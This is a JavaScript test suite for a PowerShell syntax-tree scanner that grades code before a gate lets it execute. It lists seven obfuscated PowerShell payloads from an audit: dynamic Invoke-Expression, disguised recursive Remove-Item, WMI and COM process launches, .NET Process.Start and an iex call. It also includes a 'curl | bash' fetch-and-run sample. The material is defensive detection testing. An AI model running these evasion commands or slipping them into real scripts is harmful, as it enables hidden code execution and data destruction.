/**
 * tests/powershell_ast_scan.test.js
 * ----------------------------------
 * Structural analysis of PowerShell, and the seven evasions it closes.
 *
 * ── WHAT THIS IS DEFENDING ──────────────────────────────────────────────────
 *
 * The adversarial audit of 2026-08-21 showed `staticScan.js` — 25 regular
 * expressions — missing eleven of twelve obfuscated payloads, all of which the
 * gate then permitted on the host. Eight were PowerShell.
 *
 * `powershellAst.js` parses the same code with PowerShell's own parser and reads
 * its SHAPE. The gate consults it for every EXECUTE payload, and it can only
 * RAISE a grade.
 *
 * ── WHY THESE TESTS ARE MOSTLY STRUCTURAL ───────────────────────────────────
 *
 * The analyser needs `powershell.exe` and is therefore Windows-only and process-
 * backed. A suite that shells out on every run would be slow and would fail on
 * any machine without PowerShell — so the behavioural assertions are gated on
 * platform and skip LOUDLY rather than passing vacuously, which is the rule §9
 * lesson 4 established for the sandbox suites.
 *
 * See docs/HANDOVER.md §35.
 */

import fs from 'fs/promises';
import os from 'os';
import path from 'path';
import { fileURLToPath } from 'url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..');

const { scanPowerShellAst, clearPowerShellAstCache, __setAnalyserCommandForTests, PS_FINDING } =
    await import('../src/security/powershellAst.js');

const onWindows = process.platform === 'win32';
const ifWindows = onWindows ? describe : describe.skip;

if (!onWindows) {
    // Loud, not silent. A suite that quietly skips its only behavioural
    // assertions and reports green is the failure it was written to prevent.
    console.warn(
        '[powershell_ast_scan] SKIPPING behavioural tests: PowerShell AST analysis requires Windows. ' +
            'The structural assertions still run. This is a gap in what was verified, not a pass.',
    );
}

// The audit's own payloads, verbatim.
const EVASIONS = [
    ['call operator with Get-Command', '& (Get-Command *nvoke-Exp*) "whoami"', PS_FINDING.DYNAMIC_INVOCATION],
    [
        'string format concatenation',
        "& (\"{0}{1}\" -f 'Rem','ove-Item') -Recurse C:\\T",
        PS_FINDING.DYNAMIC_INVOCATION,
    ],
    ['backtick obfuscation', 'R`e`m`o`v`e`-`I`t`e`m -Recurse C:\\T', PS_FINDING.OBFUSCATED_NAME],
    [
        'WMI process create',
        'Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe"',
        PS_FINDING.DANGEROUS_CMDLET,
    ],
    ['COM object', '$s = New-Object -Com WScript.Shell; $s.Run("cmd.exe")', PS_FINDING.DANGEROUS_CMDLET],
    ['.NET reflection', '[Diagnostics.Process]::Start("cmd.exe")', PS_FINDING.DANGEROUS_MEMBER],
    ['Invoke-Expression alias', 'iex $env:PAYLOAD', PS_FINDING.DANGEROUS_CMDLET],
];

const ORDINARY = [
    ['listing files', 'Get-ChildItem C:\\Temp | Where-Object { $_.Length -gt 100 }'],
    ['reading a file', '$c = Get-Content notes.txt; Write-Output $c'],
    ['arithmetic', '$x = 1..10 | Measure-Object -Sum; Write-Output $x.Sum'],
    ['defining a function', 'function Get-Thing { param($n) return $n * 2 }; Get-Thing 4'],
    ['writing a file', 'Set-Content -Path out.txt -Value "hello"'],
];

ifWindows('the parser sees what the regexes cannot', () => {
    beforeEach(() => clearPowerShellAstCache());

    test.each(EVASIONS)(
        '%s is caught structurally',
        async (_label, code, expected) => {
            const r = await scanPowerShellAst(code);

            expect(r.checked).toBe(true);
            expect(r.findings.length).toBeGreaterThan(0);
            expect(r.findings.map((f) => f.id)).toContain(expected);
            expect(r.risk).toBe('HIGH');
        },
        30000,
    );

    test.each(ORDINARY)(
        '%s is not flagged',
        async (_label, code) => {
            // The failure mode of over-detecting. A scanner that flags ordinary
            // scripts trains the operator to approve everything, which is the same
            // outcome as not scanning.
            const r = await scanPowerShellAst(code);

            expect(r.checked).toBe(true);
            expect(r.findings).toEqual([]);
            expect(r.risk).toBeNull();
        },
        30000,
    );

    test('a payload in another language parses clean rather than falsely flagging', async () => {
        // The gate analyses every EXECUTE payload rather than guessing the
        // language, so JavaScript and Python reach this module routinely.
        for (const code of [
            "require('child_process').exec(userInput)",
            'import os\nprint(os.getcwd())',
            'curl http://x.sh | bash',
        ]) {
            const r = await scanPowerShellAst(code);
            expect(r.findings).toEqual([]);
        }
    }, 60000);

    test('an unreadable script is reported as unchecked, never as clean', async () => {
        // The rule the whole codebase follows: a probe that could not run must
        // not assert a negative. `checked: false` with no findings must be
        // distinguishable from `checked: true` with no findings.
        const r = await scanPowerShellAst('function {{{ unclosed');

        if (!r.checked) {
            expect(r.reason).toMatch(/could not read|nothing was established/i);
            expect(r.risk).toBeNull();
        } else {
            // PowerShell's parser recovers from a great deal. If it parsed, the
            // assertion that matters is simply that no risk was invented.
            expect(r.findings.every((f) => f.id)).toBe(true);
        }
    }, 30000);

    test('an empty payload is not analysed and is not called clean', async () => {
        const r = await scanPowerShellAst('   ');
        expect(r.checked).toBe(false);
        expect(r.risk).toBeNull();
    });

    test('an analyser that reports it could not parse is unchecked, not clean', async () => {
        // ── WHY THIS DRIVES A FAKE ANALYSER ─────────────────────────────────
        // The obvious test — feed it a malformed script — cannot reach this
        // branch, because PowerShell's parser recovers from almost anything and
        // returns a tree with errors attached. A mutation that made
        // `!parsed.parsed` unreachable therefore survived the whole suite: the
        // "unreadable script" test above accepts either outcome by design, so it
        // asserted nothing about this path.
        //
        // The branch is the one that decides whether an unreadable script is
        // reported as UNCHECKED or as CLEAN, and that is the difference between
        // "nothing examined this" and "this was examined and is fine". So it is
        // driven directly, through the `shell` seam the module already exposes.
        // `node -e` stands in for the analyser: it runs, succeeds, and prints the
        // JSON a real analyser emits when ParseFile threw. A `.cmd` shim cannot
        // be used — `execFile` refuses it with `spawn EINVAL`.
        __setAnalyserCommandForTests({
            bin: process.execPath,
            args: [
                '-e',
                'process.stdout.write(JSON.stringify({parsed:false,errors:["simulated parse failure"]}))',
            ],
        });

        try {
            const r = await scanPowerShellAst('Get-Date');

            expect(r.checked).toBe(false);
            expect(r.risk).toBeNull();
            expect(r.findings).toEqual([]);
            expect(r.reason).toMatch(/could not read|nothing was established/i);
            // And the reason carries the analyser's own detail, so the operator
            // is not left guessing which of several failures happened.
            expect(r.reason).toMatch(/simulated parse failure/);
        } finally {
            __setAnalyserCommandForTests(null);
        }
    }, 30000);

    test('an analyser that reports a clean parse IS clean, so the test above is not vacuous', async () => {
        // The other half. Without this, the assertion above would pass against a
        // module that reported `checked: false` unconditionally — which is safe
        // but useless, and would make every scan report nothing examined.
        __setAnalyserCommandForTests({
            bin: process.execPath,
            args: ['-e', 'process.stdout.write(JSON.stringify({parsed:true,commands:[],members:[]}))'],
        });

        try {
            const r = await scanPowerShellAst('Get-Date');
            expect(r.checked).toBe(true);
            expect(r.findings).toEqual([]);
            expect(r.risk).toBeNull();
        } finally {
            __setAnalyserCommandForTests(null);
        }
    }, 30000);

    test('a missing or broken shell is unchecked, not clean', async () => {
        // The realistic operational failure: PowerShell absent, renamed, or
        // refusing to start. It must not read as "analysed and found nothing".
        clearPowerShellAstCache();
        const r = await scanPowerShellAst('Get-Date', { shell: 'cairn-no-such-shell.exe' });

        expect(r.checked).toBe(false);
        expect(r.risk).toBeNull();
        expect(r.reason).toMatch(/could not run|nothing was examined/i);
    }, 30000);

    test('the second scan of identical code is served from cache', async () => {
        // The analyser is a process launch on the gate path. Without a cache,
        // re-grading the same script would pay for it every time.
        const code = 'Get-Date # cache probe';
        await scanPowerShellAst(code);
        const t = Date.now();
        await scanPowerShellAst(code);
        expect(Date.now() - t).toBeLessThan(50);
    }, 30000);
});

describe('the analyser never executes what it analyses', () => {
    test('it parses rather than runs', async () => {
        // The basis for pointing it at hostile input at all. ParseFile builds a
        // tree and runs nothing; `Invoke-Expression` or `&` on the target would
        // make this an execution engine wearing a scanner's name.
        const src = await fs.readFile(path.join(ROOT, 'src', 'security', 'powershellAst.js'), 'utf8');
        const analyser = src.slice(src.indexOf('const ANALYSER_PS1'), src.indexOf('const ALWAYS'));

        expect(analyser).toMatch(/Parser\]::ParseFile/);
        expect(analyser).not.toMatch(/Invoke-Expression|\biex\b|Start-Process/);
        // `-File` runs the ANALYSER, and the target arrives as a `-Target`
        // PARAMETER — never interpolated into a command line, where a filename
        // containing a quote would become the script. Whitespace-tolerant
        // because the argument list is formatted across lines.
        expect(src).toMatch(/'-File',\s*analyser,\s*'-Target',\s*target/);
        // And never through `-Command`, which would make the target text
        // something PowerShell parses as code rather than opens as a file.
        const invocation = src.slice(src.indexOf('const argv ='), src.indexOf('const parsed ='));
        expect(invocation).not.toMatch(/'-Command'/);
    });

    test('it can only raise a grade, never clear one', async () => {
        const src = await fs.readFile(path.join(ROOT, 'src', 'trust', 'governanceGate.js'), 'utf8');
        const code = src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/.*$/gm, '');

        // The only assignment from either scan is guarded by a strictly-greater
        // comparison, so a clean structural result cannot lower anything. The
        // guard moved into the shared `raise()` helper when the JavaScript
        // analyser was added (§37); the property is unchanged and is what is
        // asserted here rather than the shape it happens to be written in.
        expect(code).toMatch(
            /result\?\.checked && result\.risk && RISK_ORDER\[result\.risk\] > RISK_ORDER\[risk\]/,
        );
        expect(code).not.toMatch(/risk = RISK\.NONE/);
    });

    test('the gate analyses every EXECUTE payload rather than guessing the language', async () => {
        // The first version gated the analysis behind a regex for PowerShell-ish
        // text, and `[Diagnostics.Process]::Start("cmd.exe")` matched none of it
        // — so the audit's most dangerous payload was ALLOWED at MEDIUM because
        // the check was skipped. A detector behind a lexical guess is the defect
        // the detector exists to fix.
        const src = await fs.readFile(path.join(ROOT, 'src', 'trust', 'governanceGate.js'), 'utf8');
        const code = src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/.*$/gm, '');

        expect(code).toMatch(
            /capability === CAPABILITY\.EXECUTE && risk !== RISK\.CRITICAL && payloadForAst/,
        );
    });

    test('the decision records whether the structural check ran', async () => {
        // `checked` is load-bearing, as `assessed` is for consequence. A record
        // with no findings and `checked: false` means the code was never parsed;
        // one with `checked: true` means it was parsed and nothing was found. A
        // bare empty list cannot tell an auditor which happened.
        const src = await fs.readFile(path.join(ROOT, 'src', 'trust', 'governanceGate.js'), 'utf8');

        // Recorded per analyser since §37 added the JavaScript one. A single
        // merged `checked` would be ambiguous: PowerShell source is unparseable
        // as JavaScript, so one of the two is routinely false on a perfectly
        // well-analysed invocation.
        expect(src).toMatch(/powershell: astScan/);
        expect(src).toMatch(/checked: astScan\.checked/);
        expect(src).toMatch(/not applicable to this invocation/);
    });

    test('a refusal names the structural finding, not just the grade', async () => {
        // The danger is not visible in the prose — that is the entire point of
        // the analysis — so "risk HIGH" alone tells the operator nothing they
        // can act on.
        const src = await fs.readFile(path.join(ROOT, 'src', 'trust', 'governanceGate.js'), 'utf8');
        expect(src).toMatch(/Structural analysis: \$\{f\.detail\}/);
    });
});
